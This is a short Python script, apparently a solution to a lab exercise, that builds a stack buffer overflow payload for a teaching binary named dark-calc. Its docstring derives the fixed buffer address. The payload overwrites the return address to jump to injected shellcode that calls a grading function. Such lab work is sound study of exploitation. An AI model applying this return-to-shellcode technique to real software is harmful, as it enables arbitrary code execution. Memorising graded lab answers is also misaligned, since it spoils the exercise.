#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc (stack execution).

dark-calc runs on a "fixed stack": init_fixed_stack() mmaps an RWX
region at the fixed address 0x721000000000 (MAP_FIXED, PROT_RWX, size
0x802000) and __wrap_main switches rsp to its top, 0x721000801000. The
address of the input buffer is therefore deterministic:

  rsp after __wrap_main's call to main  = 0x721000800ff8
  main: push rbp                       -> rsp = 0x721000800ff0
  call input (pushes return address)   -> rsp = 0x721000800fe8
  input: push rbp                      -> rbp = 0x721000800fe0
  input: sub $0x10, %rsp               -> expression = rbp-0x10
                                       = 0x721000800fd0

Exploit: overflow the 16-byte buffer and point the return address at
the buffer itself, where we place shellcode that sets edi = 4 and calls
grade_eval(4) (0x401a87), which prints "Hope A will be your grade!".

Shellcode:
  bf 04 00 00 00             mov    $0x4, %edi
  48 b8 87 1a 40 00 00 00 00 00   movabs $0x401a87, %rax
  ff d0                      call   *%rax
"""
import struct
import sys

GRADE_EVAL = 0x401A87
BUF_ADDR = 0x721000800FD0  # deterministic: fixed stack, no ASLR effect

shellcode = (
    b"\xbf\x04\x00\x00\x00"          # mov $0x4, %edi
    + b"\x48\xb8" + struct.pack("<Q", GRADE_EVAL)  # movabs $grade_eval, %rax
    + b"\xff\xd0"                    # call *%rax
)

payload = (
    shellcode
    + b"A" * (24 - len(shellcode))   # fill buffer + saved rbp slot
    + struct.pack("<Q", BUF_ADDR)    # return address -> shellcode
    + b"\n"
)

sys.stdout.buffer.write(payload)
